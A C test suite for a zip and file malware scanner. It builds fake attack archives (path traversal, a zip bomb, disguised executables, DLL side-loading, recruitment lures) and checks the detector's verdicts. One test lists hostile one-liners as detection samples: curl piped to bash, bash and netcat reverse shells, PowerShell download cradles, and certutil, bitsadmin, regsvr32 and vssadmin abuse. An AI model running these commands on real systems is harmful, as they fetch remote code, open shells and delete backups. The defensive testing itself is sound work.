/* test_zipcheck.c - tests.
 *
 * Builds fake "attack" zips in memory and checks the verdict for each one
 * (same cases as test_zipcheck.py, plus a few more), then pokes at the
 * inflate, SHA-256 and CRC code directly. Nothing here is real malware -
 * the "programs" are just "MZ" followed by zeros.
 *
 *   test_zipcheck [DATASET_DIR]     (DATASET_DIR: optional jobguard dataset) */
#ifndef _WIN32
#define _POSIX_C_SOURCE 200809L
#endif
#include "zc_core.h"
#include "zc_inflate.h"
#include "zc_sha256.h"
#include "zc_pe.h"
#include "zc_explain.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#ifdef _WIN32
#include <direct.h>
#define make_dir(p) _mkdir(p)
#else
#include <sys/stat.h>
#define make_dir(p) mkdir(p, 0700)
#endif

static int failures = 0, checks_run = 0;
#define CHECK(cond, ...) do { checks_run++; if (!(cond)) { failures++; printf("    FAIL %s:%d: ", __FILE__, __LINE__); printf(__VA_ARGS__); printf("\n"); } } while (0)

/* buffers */
typedef struct { uint8_t *p; size_t n, cap; } buf;
static void put(buf *b, const void *d, size_t n) {
    if (b->n + n > b->cap) { b->cap = (b->n + n) * 2 + 256; b->p = (uint8_t *)realloc(b->p, b->cap); }
    memcpy(b->p + b->n, d, n); b->n += n;
}
static void put16(buf *b, unsigned v) { uint8_t t[2] = {(uint8_t)v, (uint8_t)(v >> 8)}; put(b, t, 2); }
static void put32(buf *b, uint32_t v) { uint8_t t[4] = {(uint8_t)v, (uint8_t)(v >> 8), (uint8_t)(v >> 16), (uint8_t)(v >> 24)}; put(b, t, 4); }

/* minimal deflate writer */
typedef struct { buf *b; uint32_t acc; int n; } bw;
static void bits(bw *w, uint32_t v, int n) {               /* LSB first */
    for (int i = 0; i < n; i++) { w->acc |= ((v >> i) & 1u) << w->n; if (++w->n == 8) { uint8_t c = (uint8_t)w->acc; put(w->b, &c, 1); w->acc = 0; w->n = 0; } }
}
static void huff(bw *w, uint32_t code, int len) {           /* Huffman codes go MSB first */
    for (int i = len - 1; i >= 0; i--) bits(w, (code >> i) & 1u, 1);
}
static void bw_flush(bw *w) { if (w->n) { uint8_t c = (uint8_t)w->acc; put(w->b, &c, 1); w->acc = 0; w->n = 0; } }

static void fixed_sym(bw *w, int sym) {
    if (sym < 144) huff(w, 0x30u + (unsigned)sym, 8);
    else if (sym < 256) huff(w, 0x190u + (unsigned)(sym - 144), 9);
    else if (sym < 280) huff(w, (unsigned)(sym - 256), 7);
    else huff(w, 0xC0u + (unsigned)(sym - 280), 8);
}
static const int LBASE[29] = {3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,67,83,99,115,131,163,195,227,258};
static const int LEXT[29] = {0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0};

/* One fixed-Huffman block; runs of a repeated byte become distance-1 matches. */
static void deflate_fixed(buf *out, const uint8_t *d, size_t n) {
    bw w = {out, 0, 0};
    bits(&w, 1, 1); bits(&w, 1, 2);
    size_t i = 0;
    while (i < n) {
        size_t run = 0;
        if (i > 0) while (i + run < n && d[i + run] == d[i - 1] && run < 258) run++;
        if (run >= 3) {
            int k = 28; while (LBASE[k] > (int)run) k--;
            fixed_sym(&w, 257 + k);
            bits(&w, (uint32_t)((int)run - LBASE[k]), LEXT[k]);
            huff(&w, 0, 5);                                     /* distance code 0 = 1 */
            i += run;
        } else fixed_sym(&w, d[i++]);
    }
    fixed_sym(&w, 256);
    bw_flush(&w);
}
static void deflate_stored(buf *out, const uint8_t *d, size_t n) {
    size_t i = 0;
    do {
        size_t k = n - i > 65535 ? 65535 : n - i;
        uint8_t h = (uint8_t)(i + k >= n ? 1 : 0);
        put(out, &h, 1); put16(out, (unsigned)k); put16(out, (unsigned)(~k & 0xffff));
        put(out, d + i, k); i += k;
    } while (i < n);
}
/* A zip bomb the way zlib -9 builds it: one dynamic block where "length 258"
 * has a 1-bit code, so 258 zero bytes cost 2 bits. Output is 1 + 258*runs zeros. */
static void deflate_zero_bomb(buf *out, size_t runs) {
    bw w = {out, 0, 0};
    bits(&w, 1, 1); bits(&w, 2, 2);
    bits(&w, 29, 5); bits(&w, 0, 5); bits(&w, 14, 4);         /* HLIT 286, HDIST 1, HCLEN 18 */
    static const int order[19] = {16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15};
    int cl[19] = {0}; cl[18] = 1; cl[1] = 2; cl[2] = 2;       /* codes: 18='0', 1='10', 2='11' */
    for (int i = 0; i < 18; i++) bits(&w, (uint32_t)cl[order[i]], 3);
    #define CL1 huff(&w, 2, 2)
    #define CL2 huff(&w, 3, 2)
    #define Z(n) do { huff(&w, 0, 1); bits(&w, (uint32_t)((n) - 11), 7); } while (0)
    CL2; Z(138); Z(117);           /* sym 0 len 2, syms 1..255 unused */
    CL2; Z(28);                    /* sym 256 len 2, 257..284 unused */
    CL1;                           /* sym 285 (length 258) len 1 */
    CL1;                           /* distance 0 len 1 */
    /* litlen codes: 285='0', 0='10', 256='11'; distance 0 = '0' */
    huff(&w, 2, 2);                /* literal 0 */
    for (size_t r = 0; r < runs; r++) { huff(&w, 0, 1); huff(&w, 0, 1); }
    huff(&w, 3, 2);                /* end of block */
    bw_flush(&w);
}

/* zip writer */
typedef struct {
    const char *name; const uint8_t *data; size_t len;
    int method;                 /* 0 stored, 8 deflate (fixed) */
    uint16_t made_by; uint32_t ext_attr;
    const uint8_t *raw_deflate; size_t raw_len; uint32_t fake_size; /* prebuilt stream */
} zent;
typedef struct { buf b; buf cd; int count; } zw;
static void zw_add(zw *z, zent e) {
    buf comp = {0};
    uint32_t crc = zc_crc32(0, e.data, e.len);
    if (e.raw_deflate) { put(&comp, e.raw_deflate, e.raw_len); e.method = 8; }
    else if (e.method == 8) deflate_fixed(&comp, e.data, e.len);
    else put(&comp, e.data, e.len);
    uint32_t usize = e.fake_size ? e.fake_size : (uint32_t)e.len;
    size_t nl = strlen(e.name);
    int utf8 = 0; for (size_t i = 0; i < nl; i++) if ((uint8_t)e.name[i] >= 0x80) utf8 = 1;
    uint16_t flags = utf8 ? 0x800 : 0;
    uint32_t off = (uint32_t)z->b.n;
    put32(&z->b, 0x04034b50); put16(&z->b, 20); put16(&z->b, flags); put16(&z->b, (unsigned)e.method);
    put16(&z->b, 0x6000); put16(&z->b, 0x5b92);           /* 2025-12-18 12:00 */
    put32(&z->b, crc); put32(&z->b, (uint32_t)comp.n); put32(&z->b, usize);
    put16(&z->b, (unsigned)nl); put16(&z->b, 0); put(&z->b, e.name, nl);
    put(&z->b, comp.p, comp.n);
    put32(&z->cd, 0x02014b50); put16(&z->cd, e.made_by ? e.made_by : 20); put16(&z->cd, 20);
    put16(&z->cd, flags); put16(&z->cd, (unsigned)e.method); put16(&z->cd, 0x6000); put16(&z->cd, 0x5b92);
    put32(&z->cd, crc); put32(&z->cd, (uint32_t)comp.n); put32(&z->cd, usize);
    put16(&z->cd, (unsigned)nl); put16(&z->cd, 0); put16(&z->cd, 0); put16(&z->cd, 0); put16(&z->cd, 0);
    put32(&z->cd, e.ext_attr); put32(&z->cd, off); put(&z->cd, e.name, nl);
    z->count++;
    free(comp.p);
}
static buf zw_finish(zw *z, const char *comment) {
    uint32_t cdoff = (uint32_t)z->b.n;
    put(&z->b, z->cd.p, z->cd.n);
    size_t cl = comment ? strlen(comment) : 0;
    put32(&z->b, 0x06054b50); put16(&z->b, 0); put16(&z->b, 0);
    put16(&z->b, (unsigned)z->count); put16(&z->b, (unsigned)z->count);
    put32(&z->b, (uint32_t)z->cd.n); put32(&z->b, cdoff); put16(&z->b, (unsigned)cl);
    if (cl) put(&z->b, comment, cl);
    free(z->cd.p);
    return z->b;
}
static zent entry(const char *name, const void *data, size_t len)
{
    zent e;
    memset(&e, 0, sizeof e);
    e.name = name;
    e.data = (const uint8_t *)data;
    e.len = len;
    e.method = 8;
    return e;
}
#define text_entry(name, str) entry(name, str, strlen(str))

/* zip with the given entries (NULL-terminated array) */
static buf zip_of(const zent *ents, int n, const char *comment) {
    zw z; memset(&z, 0, sizeof z);
    for (int i = 0; i < n; i++) zw_add(&z, ents[i]);
    return zw_finish(&z, comment);
}

/* scan helpers */
static char tmpdir[1024];
static char *write_tmp(const char *name, const uint8_t *d, size_t n) {
    char *p = (char *)malloc(strlen(tmpdir) + strlen(name) + 2);
    sprintf(p, "%s/%s", tmpdir, name);
    FILE *f = fopen(p, "wb");
    if (!f) { perror(p); exit(3); }
    fwrite(d, 1, n, f); fclose(f);
    return p;
}
static zc_report *scan_buf(const char *name, buf b) {      /* takes ownership of b */
    char *p = write_tmp(name, b.p, b.n);
    zc_report *r = zc_analyze_file(p, 3, NULL, NULL, NULL);
    free(p); free(b.p);
    return r;
}
static buf copy_of(buf b) { buf c = b; c.p = (uint8_t *)malloc(b.n ? b.n : 1); memcpy(c.p, b.p, b.n); return c; }
static int has(const zc_report *r, const char *check) {
    for (size_t i = 0; i < r->nfindings; i++) if (!strcmp(r->findings[i].check, check)) return 1;
    return 0;
}
static int entry_has(const zc_report *r, const char *sub) {
    for (size_t i = 0; i < r->nfindings; i++) if (r->findings[i].entry && strstr(r->findings[i].entry, sub)) return 1;
    return 0;
}
static void dump(const zc_report *r) {
    printf("      verdict %s score %d\n", zc_verdict_name(r->verdict), r->score);
    for (size_t i = 0; i < r->nfindings; i++)
        printf("      - %s %s: %s [%s]\n", zc_sev_name(r->findings[i].sev), r->findings[i].check, r->findings[i].message, r->findings[i].entry ? r->findings[i].entry : "");
}
#define VERDICT(r, v) do { CHECK((r)->verdict == (v), "verdict %s, expected %s", zc_verdict_name((r)->verdict), zc_verdict_name(v)); if ((r)->verdict != (v)) dump(r); } while (0)
#define HAS(r, c) do { CHECK(has(r, c), "missing finding '%s'", c); if (!has(r, c)) dump(r); } while (0)

static const uint8_t FAKE_PE[202] = {'M', 'Z'};

/* the tests */
static void test_clean(void) {
    char txt[700] = ""; for (int i = 0; i < 100; i++) strcat(txt, "hello ");
    uint8_t png[508] = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n'};
    for (int i = 8; i < 508; i++) png[i] = (uint8_t)(i * 7919 % 251);
    zent e[] = {text_entry("docs/readme.txt", txt), entry("img/logo.png", png, sizeof png)};
    zc_report *r = scan_buf("clean.zip", zip_of(e, 2, NULL));
    VERDICT(r, ZC_CLEAN);
    CHECK(r->entries == 2, "entries %ld", r->entries);
    CHECK(r->nhashes == 2, "hashes %zu", r->nhashes);
    zc_report_free(r);
}
static void test_zip_slip(void) {
    zent e[] = {text_entry("../../etc/cron.d/evil", "x")};
    zc_report *r = scan_buf("slip.zip", zip_of(e, 1, NULL));
    VERDICT(r, ZC_MALICIOUS); HAS(r, "path-traversal"); zc_report_free(r);
}
static void test_absolute_path(void) {
    zent e[] = {text_entry("/tmp/owned", "x")};
    zc_report *r = scan_buf("abs.zip", zip_of(e, 1, NULL));
    HAS(r, "absolute-path"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_double_extension(void) {
    zent e[] = {entry("Invoice_2026.pdf.exe", FAKE_PE, sizeof FAKE_PE)};
    zc_report *r = scan_buf("dbl.zip", zip_of(e, 1, NULL));
    HAS(r, "double-extension"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_disguised_exe(void) {
    zent e[] = {entry("photo.jpg", FAKE_PE, sizeof FAKE_PE)};
    zc_report *r = scan_buf("disg.zip", zip_of(e, 1, NULL));
    HAS(r, "disguised-executable"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_rtlo(void) {
    zent e[] = {entry("invoice\xe2\x80\xae" "fdp.exe", FAKE_PE, sizeof FAKE_PE)};
    zc_report *r = scan_buf("rtlo.zip", zip_of(e, 1, NULL));
    HAS(r, "name-bidi-override"); VERDICT(r, ZC_MALICIOUS);
    CHECK(entry_has(r, "invoice\\u202efdp.exe"), "RTLO name should be shown escaped");
    zc_report_free(r);
}
static void test_broken_exe_is_suspicious(void) {      /* FAKE_PE has no sections: no real program looks like that */
    zent e[] = {entry("setup.exe", FAKE_PE, sizeof FAKE_PE)};
    zc_report *r = scan_buf("exe.zip", zip_of(e, 1, NULL));
    VERDICT(r, ZC_SUSPICIOUS); zc_report_free(r);
}
static void test_script_indicators(void) {
    char ps[400] = "powershell -nop -w hidden -enc ";
    for (int i = 0; i < 60; i++) strcat(ps, "A");
    strcat(ps, "\nIEX (New-Object Net.WebClient).DownloadString('http://x')");
    zent e[] = {text_entry("run.ps1", ps)};
    zc_report *r = scan_buf("ps.zip", zip_of(e, 1, NULL));
    HAS(r, "script-indicator"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_zip_bomb(void) {
    size_t runs = (120u * 1024 * 1024) / 258;          /* ~120 MiB of zeros */
    buf comp = {0};
    deflate_zero_bomb(&comp, runs);
    size_t usize = 1 + 258 * runs;
    /* CRC of all zeros, computed in pieces */
    static uint8_t zeros[65536];
    uint32_t crc = 0; size_t left = usize;
    while (left) { size_t k = left < sizeof zeros ? left : sizeof zeros; crc = zc_crc32(crc, zeros, k); left -= k; }
    (void)crc;
    zent e = entry("zeros.bin", zeros, 0);
    e.raw_deflate = comp.p; e.raw_len = comp.n; e.fake_size = (uint32_t)usize;
    zw z; memset(&z, 0, sizeof z); zw_add(&z, e);
    buf b = zw_finish(&z, NULL);
    /* fix the CRC fields (zw_add hashed an empty buffer) */
    for (size_t i = 0; i + 4 <= b.n; i++) {
        uint32_t sig = (uint32_t)b.p[i] | (uint32_t)b.p[i+1] << 8 | (uint32_t)b.p[i+2] << 16 | (uint32_t)b.p[i+3] << 24;
        size_t at = sig == 0x04034b50 ? i + 14 : sig == 0x02014b50 ? i + 16 : 0;
        if (at) { b.p[at] = (uint8_t)crc; b.p[at+1] = (uint8_t)(crc >> 8); b.p[at+2] = (uint8_t)(crc >> 16); b.p[at+3] = (uint8_t)(crc >> 24); }
        if (sig == 0x04034b50) i += 30 + comp.n;
    }
    zc_report *r = scan_buf("bomb.zip", b);
    CHECK(has(r, "high-compression-ratio") || has(r, "zip-bomb-ratio"), "no ratio finding");
    VERDICT(r, ZC_MALICIOUS);
    CHECK(!has(r, "crc-mismatch") && !has(r, "malformed-entry"), "bomb stream should decode cleanly");
    zc_report_free(r); free(comp.p);
}
static void test_nested(void) {
    zent in[] = {entry("payload.pdf.scr", FAKE_PE, sizeof FAKE_PE)};
    buf inner = zip_of(in, 1, NULL);
    zent md[] = {entry("inner.zip", inner.p, inner.n)};
    buf mid = zip_of(md, 1, NULL);
    zent top[] = {entry("mid.zip", mid.p, mid.n)};
    zc_report *r = scan_buf("nested.zip", zip_of(top, 1, NULL));
    HAS(r, "double-extension");
    CHECK(entry_has(r, "mid.zip!/inner.zip!/payload.pdf.scr"), "nested path missing");
    zc_report_free(r); free(inner.p); free(mid.p);
}
static void test_deep_nesting(void) {
    zent a[] = {text_entry("a.txt", "x")};
    buf data = zip_of(a, 1, NULL);
    char nm[24];
    for (int i = 0; i < 5; i++) {
        snprintf(nm, sizeof nm, "l%d.zip", i);
        zent l[] = {entry(nm, data.p, data.n)};
        buf next = zip_of(l, 1, NULL);
        free(data.p);
        data = next;
    }
    zent t[] = {entry("top.zip", data.p, data.n)};
    zc_report *r = scan_buf("deep.zip", zip_of(t, 1, NULL));
    HAS(r, "deep-nesting"); zc_report_free(r); free(data.p);
}
static void test_symlink_escape(void) {
    zent e = text_entry("link", "../../../../home/user/.ssh/authorized_keys");
    e.made_by = 3 << 8 | 20; e.ext_attr = (0120000u | 0777u) << 16;
    zc_report *r = scan_buf("sym.zip", zip_of(&e, 1, NULL));
    HAS(r, "symlink-escape"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_macro_doc(void) {
    uint8_t ole[104] = {0xd0, 0xcf, 0x11, 0xe0};
    zent d[] = {text_entry("[Content_Types].xml", "<x/>"), entry("word/vbaProject.bin", ole, sizeof ole)};
    buf docm = zip_of(d, 2, NULL);
    zent t[] = {entry("report.docm", docm.p, docm.n)};
    zc_report *r = scan_buf("macro.zip", zip_of(t, 1, NULL));
    HAS(r, "macro-document"); HAS(r, "ooxml-macros"); zc_report_free(r); free(docm.p);
}
static size_t find_sig(const buf *b, uint32_t sig, size_t from) {
    for (size_t i = from; i + 4 <= b->n; i++)
        if (((uint32_t)b->p[i] | (uint32_t)b->p[i+1] << 8 | (uint32_t)b->p[i+2] << 16 | (uint32_t)b->p[i+3] << 24) == sig) return i;
    return (size_t)-1;
}
static void test_encrypted_exe_flag(void) {
    zent e[] = {entry("update.exe", FAKE_PE, sizeof FAKE_PE)};
    buf b = zip_of(e, 1, NULL);
    b.p[find_sig(&b, 0x04034b50, 0) + 6] |= 1;
    b.p[find_sig(&b, 0x02014b50, 0) + 8] |= 1;
    zc_report *r = scan_buf("enc.zip", b);
    HAS(r, "encrypted-payload"); zc_report_free(r);
}
static void test_overlapping_entries(void) {
    char a[1001], bb[1001];
    memset(a, 'A', 1000); a[1000] = 0; memset(bb, 'B', 1000); bb[1000] = 0;
    zent e[] = {text_entry("a.txt", a), text_entry("b.txt", bb)};
    buf b = zip_of(e, 2, NULL);
    size_t cd1 = find_sig(&b, 0x02014b50, 0), cd2 = find_sig(&b, 0x02014b50, cd1 + 4);
    memset(b.p + cd2 + 42, 0, 4);                     /* b.txt -> offset of a.txt */
    zc_report *r = scan_buf("overlap.zip", b);
    CHECK(has(r, "overlapping-entries") || has(r, "header-name-mismatch"), "no overlap finding");
    VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_sfx_prepended(void) {
    zent e[] = {text_entry("a.txt", "hello")};
    buf z = zip_of(e, 1, NULL), b = {0};
    put(&b, FAKE_PE, sizeof FAKE_PE); put(&b, z.p, z.n);
    zc_report *r = scan_buf("sfx.zip", b);
    HAS(r, "prepended-executable"); zc_report_free(r); free(z.p);
}
static void test_not_zip_exe(void) {
    buf b = {0}; put(&b, FAKE_PE, sizeof FAKE_PE);
    zc_report *r = scan_buf("fake.zip", b);
    VERDICT(r, ZC_MALICIOUS); HAS(r, "disguised-executable"); zc_report_free(r);
}
static void test_corrupt(void) {
    char t[700] = ""; for (int i = 0; i < 50; i++) strcat(t, "hello world ");
    zent e[] = {text_entry("a.txt", t)};
    buf b = zip_of(e, 1, NULL);
    b.p[find_sig(&b, 0x02014b50, 0) + 16] ^= 0xFF;
    b.p[find_sig(&b, 0x04034b50, 0) + 14] ^= 0xFF;
    zc_report *r = scan_buf("crc.zip", b);
    HAS(r, "crc-mismatch"); zc_report_free(r);
}
/* extra cases beyond the Python suite */
static void test_lying_size(void) {
    static uint8_t big[2 * 1024 * 1024];
    zent e = entry("report.txt", big, sizeof big);
    e.fake_size = 4096;
    zc_report *r = scan_buf("lie.zip", zip_of(&e, 1, NULL));
    HAS(r, "size-lie"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_decoy_pair(void) {
    zent e[] = {entry("Offer.exe", FAKE_PE, sizeof FAKE_PE), text_entry("Offer.pdf", "%PDF-1.4"), entry("vcruntime140.dll", FAKE_PE, sizeof FAKE_PE)};
    zc_report *r = scan_buf("decoy.zip", zip_of(e, 3, NULL));
    HAS(r, "decoy-pair"); VERDICT(r, ZC_MALICIOUS); zc_report_free(r);
}
static void test_script_patterns(void) {
    static const struct { const char *name, *text; } cases[] = {
        {"a.sh", "curl -s http://x/y | bash\n"},
        {"b.sh", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"},
        {"c.js", "eval(atob('ZXZpbA=='))"},
        {"d.bat", "certutil -urlcache -f http://x a.exe"},
        {"e.bat", "vssadmin delete shadows /all /quiet"},
        {"f.bat", "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll"},
        {"g.bat", "bitsadmin /transfer job http://x c:\\a.exe"},
        {"h.vbs", "Set o = CreateObject(\"WScript.Shell\")"},
        {"i.sh", "nc -e /bin/sh 1.2.3.4 9"},
        {"j.vbs", "Sub AutoOpen()"},
    };
    for (size_t i = 0; i < sizeof cases / sizeof *cases; i++) {
        zent e[] = {text_entry(cases[i].name, cases[i].text)};
        zc_report *r = scan_buf("pat.zip", zip_of(e, 1, NULL));
        CHECK(has(r, "script-indicator"), "pattern not detected in: %s", cases[i].text);
        zc_report_free(r);
    }
    zent ok[] = {text_entry("notes.txt", "Please download the file and evaluate it. The cat sat on the mat.")};
    zc_report *r = scan_buf("ok.zip", zip_of(ok, 1, NULL));
    VERDICT(r, ZC_CLEAN); zc_report_free(r);
}
static void test_pdf_active(void) {
    zent e[] = {text_entry("x.pdf", "%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>")};
    zc_report *r = scan_buf("pdf.zip", zip_of(e, 1, NULL));
    HAS(r, "pdf-javascript"); HAS(r, "pdf-autoaction"); zc_report_free(r);
}
static void test_stored_and_comment(void) {
    zent e = text_entry("a.txt", "plain text"); e.method = 0;
    zc_report *r = scan_buf("stored.zip", zip_of(&e, 1, "powershell IEX (iwr http://x)"));
    HAS(r, "comment-script"); zc_report_free(r);
}
static void test_events(void);

/* unit tests */
static int collect(void *u, const uint8_t *p, size_t n) { put((buf *)u, p, n); return 0; }
typedef struct { const uint8_t *p; size_t n, i; } src_t;
static int next_byte(void *u) { src_t *s = (src_t *)u; return s->i < s->n ? s->p[s->i++] : -1; }

static void test_inflate(void) {
    static uint8_t data[300000];
    for (size_t i = 0; i < sizeof data; i++) data[i] = (uint8_t)((i / 1000) % 3 == 0 ? 'z' : (i * 2654435761u) >> 24);
    for (int mode = 0; mode < 2; mode++) {
        buf comp = {0}, out = {0};
        if (mode == 0) deflate_fixed(&comp, data, sizeof data); else deflate_stored(&comp, data, sizeof data);
        src_t s = {comp.p, comp.n, 0};
        uint64_t produced = 0;
        int rc = zc_inflate(next_byte, &s, collect, &out, &produced);
        CHECK(rc == ZC_INFLATE_OK, "inflate mode %d rc %d", mode, rc);
        CHECK(out.n == sizeof data && produced == sizeof data && !memcmp(out.p, data, sizeof data), "inflate mode %d roundtrip", mode);
        s.n = comp.n / 2; s.i = 0; out.n = 0;
        rc = zc_inflate(next_byte, &s, collect, &out, &produced);
        CHECK(rc == ZC_INFLATE_TRUNCATED, "truncated stream rc %d", rc);
        free(comp.p); free(out.p);
    }
    uint8_t bad[] = {0x07, 0xff, 0xff};                 /* block type 3 = invalid */
    src_t s = {bad, sizeof bad, 0}; buf out = {0}; uint64_t produced;
    CHECK(zc_inflate(next_byte, &s, collect, &out, &produced) == ZC_INFLATE_BAD_DATA, "bad block type");
    /* "hello" from zlib: raw deflate of b"hello hello hello" */
    static const uint8_t z[] = {0xcb, 0x48, 0xcd, 0xc9, 0xc9, 0x57, 0xc8, 0x40, 0x90, 0x00};
    s.p = z; s.n = sizeof z; s.i = 0; out.n = 0;
    int rc = zc_inflate(next_byte, &s, collect, &out, &produced);
    CHECK(rc == ZC_INFLATE_OK && out.n == 17 && !memcmp(out.p, "hello hello hello", 17), "zlib stream (rc %d, %zu bytes)", rc, out.n);
    free(out.p);
}
static void test_sha256_crc(void) {
    zc_sha256 c; char hex[65];
    zc_sha256_init(&c); zc_sha256_hex(&c, hex);
    CHECK(!strcmp(hex, "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"), "sha256('')");
    zc_sha256_init(&c); zc_sha256_update(&c, "abc", 3); zc_sha256_hex(&c, hex);
    CHECK(!strcmp(hex, "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"), "sha256('abc')");
    const char *m = "abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq";
    zc_sha256_init(&c); for (const char *p = m; *p; p++) zc_sha256_update(&c, p, 1); zc_sha256_hex(&c, hex);
    CHECK(!strcmp(hex, "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1"), "sha256 448-bit");
    CHECK(zc_crc32(0, "123456789", 9) == 0xCBF43926u, "crc32 check value");
}

/* live events */
typedef struct { int entries, infos, findings, done; } evcount;
static void on_event(void *u, int ev, const void *data) {
    evcount *c = (evcount *)u; (void)data;
    if (ev == ZC_EV_ENTRY) c->entries++;
    else if (ev == ZC_EV_INFO) c->infos++;
    else if (ev == ZC_EV_FINDING) c->findings++;
    else if (ev == ZC_EV_DONE) c->done++;
}
static void test_events(void) {
    zent in[] = {entry("x.exe", FAKE_PE, sizeof FAKE_PE)};
    buf inner = zip_of(in, 1, NULL);
    zent e[] = {text_entry("a.txt", "hi"), entry("b.zip", inner.p, inner.n), text_entry("dir/", "")};
    buf b = zip_of(e, 3, NULL);
    char *p = write_tmp("events.zip", b.p, b.n);
    evcount c = {0};
    zc_report *r = zc_analyze_file(p, 3, on_event, &c, NULL);
    CHECK(c.entries == 4, "entry events %d", c.entries);
    CHECK(c.infos == 3, "info events %d", c.infos);
    CHECK(c.findings == (int)r->nfindings, "finding events %d vs %zu", c.findings, r->nfindings);
    CHECK(c.done == 1, "done events %d", c.done);
    char *j = zc_report_json(r, 1);
    CHECK(strstr(j, "\"verdict\": \"suspicious\"") != NULL, "json verdict");
    free(j); zc_report_free(r); free(p); free(inner.p); free(b.p);
}

/* JobGuard features: any file, folders, package rules, levels, reports */
static void test_single_files(void) {
    buf t = {0}; put(&t, (const uint8_t *)"just some notes\n", 16);
    zc_report *r = scan_buf("notes.txt", copy_of(t));
    VERDICT(r, ZC_CLEAN);
    CHECK(r->entries == 1 && r->level == 1 && !r->error, "plain file: entries %ld level %d", r->entries, r->level);
    CHECK(r->nhashes == 1 && !strcmp(r->hashes[0].sha256, r->sha256), "plain file hash");
    zc_report_free(r);

    buf pe = {0}; put(&pe, FAKE_PE, sizeof FAKE_PE);
    r = scan_buf("Invoice.pdf", copy_of(pe));
    VERDICT(r, ZC_MALICIOUS); HAS(r, "disguised-executable"); HAS(r, "program-named-like-document");
    CHECK(r->level == 4, "level %d", r->level);
    zc_report_free(r);

    r = scan_buf("Offer.pdf.exe", pe);
    HAS(r, "double-extension"); zc_report_free(r);

    r = scan_buf("photos.zip", t);
    HAS(r, "not-a-zip"); VERDICT(r, ZC_CLEAN);
    CHECK(r->level == 2, "not-a-zip level %d", r->level);
    zc_report_free(r);

    zc_report *missing = zc_analyze_path("/no/such/file/here.zip", 3, NULL, NULL, NULL);
    VERDICT(missing, ZC_ERROR);
    CHECK(missing->level == 0, "error level %d", missing->level);
    zc_report_free(missing);
}

static char *put_file(const char *dir, const char *name, const uint8_t *d, size_t n) {
    char rel[1024];
    snprintf(rel, sizeof rel, "%s/%s", dir + strlen(tmpdir) + 1, name);
    return write_tmp(rel, d, n);
}

static void test_folder(void) {
    char dir[1100], sub[1200];
    snprintf(dir, sizeof dir, "%s/zc_folder_test", tmpdir);
    snprintf(sub, sizeof sub, "%s/extra", dir);
    make_dir(dir); make_dir(sub);
    free(put_file(dir, "EXP_Role_Information.exe", FAKE_PE, sizeof FAKE_PE));
    free(put_file(dir, "EXP_Role_Information.pdf", (const uint8_t *)"%PDF-1.4", 8));
    free(put_file(dir, "version.dll", FAKE_PE, sizeof FAKE_PE));
    zent e[] = {text_entry("../../evil.txt", "x")};
    buf z = zip_of(e, 1, NULL);
    free(put_file(sub, "inner.zip", z.p, z.n));
    free(z.p);
    evcount c = {0};
    zc_report *r = zc_analyze_path(dir, 3, on_event, &c, NULL);
    VERDICT(r, ZC_MALICIOUS);
    CHECK(r->is_folder && r->entries == 4, "folder: is_folder %d entries %ld", r->is_folder, r->entries);
    HAS(r, "dll-sideloading"); HAS(r, "decoy-pair"); HAS(r, "recruitment-lure"); HAS(r, "system-dll-name");
    CHECK(entry_has(r, "extra/inner.zip!/../../evil.txt"), "zip inside the folder is opened");
    CHECK(c.entries == 5 && c.done == 1, "folder events: %d entries", c.entries);
    zc_report_free(r);

    /* a program and its own DLLs, no lure, no documents: noted, not alarmed */
    char dir2[1100];
    snprintf(dir2, sizeof dir2, "%s/zc_folder_app", tmpdir);
    make_dir(dir2);
    {   /* left over from an earlier run */
        char old[1200];
        snprintf(old, sizeof old, "%s/vcruntime140.dll", dir2);
        remove(old);
    }
    free(put_file(dir2, "Editor.exe", FAKE_PE, sizeof FAKE_PE));
    free(put_file(dir2, "plugins.dll", FAKE_PE, sizeof FAKE_PE));
    r = zc_analyze_path(dir2, 3, NULL, NULL, NULL);
    HAS(r, "bundled-dlls");
    CHECK(!has(r, "dll-sideloading"), "no side-loading alarm for a plain app folder");
    zc_report_free(r);

    /* the same app with an unsigned copy of a Microsoft runtime DLL: the real one is always signed */
    free(put_file(dir2, "vcruntime140.dll", FAKE_PE, sizeof FAKE_PE));
    r = zc_analyze_path(dir2, 3, NULL, NULL, NULL);
    HAS(r, "system-dll-name"); HAS(r, "dll-sideloading");
    zc_report_free(r);
}

static void test_sideloading_zip(void) {
    zent e[] = {entry("Setup.exe", FAKE_PE, sizeof FAKE_PE), entry("AppvIsvSubsystems64.dll", FAKE_PE, sizeof FAKE_PE),
                text_entry("Read me.txt", "install")};
    zc_report *r = scan_buf("tools.zip", zip_of(e, 3, NULL));
    HAS(r, "dll-sideloading");
    for (size_t i = 0; i < r->nfindings; i++)
        if (!strcmp(r->findings[i].check, "system-dll-name")) CHECK(r->findings[i].sev == ZC_MEDIUM, "App-V name is medium");
    zc_report_free(r);

    zent f[] = {entry("run.exe", FAKE_PE, sizeof FAKE_PE)};
    r = scan_buf("Job_Offer_Pack.zip", zip_of(f, 1, NULL));
    HAS(r, "recruitment-lure"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r);
}

static void test_defender_parse(void) {
    char *names = NULL;
    int n = zc_defender_parse("Scan starting...\r\nScan finished.\r\nScanning C:\\x.zip found no threats.\r\n", &names);
    CHECK(n == 0 && names == NULL, "no threats: %d", n);
